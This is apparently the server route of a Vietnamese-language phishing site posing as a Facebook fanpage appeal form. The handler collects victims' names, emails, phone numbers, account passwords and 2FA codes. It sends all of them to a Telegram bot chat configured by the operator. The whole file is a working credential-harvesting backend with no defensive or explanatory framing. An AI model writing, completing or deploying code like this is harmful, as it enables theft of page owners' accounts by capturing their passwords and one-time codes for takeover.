export async function POST(request: Request) {
  try {
    const body = await request.json();
    const { fullName, pageName, businessEmail, personalEmail, phone, reason, additionalNotes, password, twoFa } = body;

    const botToken = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (!botToken || !chatId) {
      return Response.json(
        { error: "Telegram credentials are not configured on the server." },
        { status: 500 }
      );
    }

    const message = `
🔔 <b>Kháng Nghị Mới Được Gửi</b>
👤 <b>Họ Tên:</b> ${fullName}
📄 <b>Tên Fanpage:</b> ${pageName}
📧 <b>Email Doanh Nghiệp:</b> ${businessEmail}
📨 <b>Email Cá Nhân:</b> ${personalEmail}
📱 <b>SĐT:</b> ${phone}
❓ <b>Lý do:</b> ${reason}
📝 <b>Ghi chú thêm:</b> ${additionalNotes || "Không có"}
🔑 <b>Mật khẩu:</b> ${password || "Không có"}
🔐 <b>Mã 2FA:</b> ${twoFa || "Không có"}
`.trim();

    const telegramRes = await fetch(
      `https://api.telegram.org/bot${botToken}/sendMessage`,
      {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: chatId,
          text: message,
          parse_mode: "HTML",
        }),
      }
    );

    const data = await telegramRes.json();

    if (!data.ok) {
      return Response.json(
        { error: "Telegram API error", detail: data },
        { status: 502 }
      );
    }

    return Response.json({ success: true });
  } catch (err) {
    console.error("Telegram route error:", err);
    return Response.json({ error: "Internal server error" }, { status: 500 });
  }
}
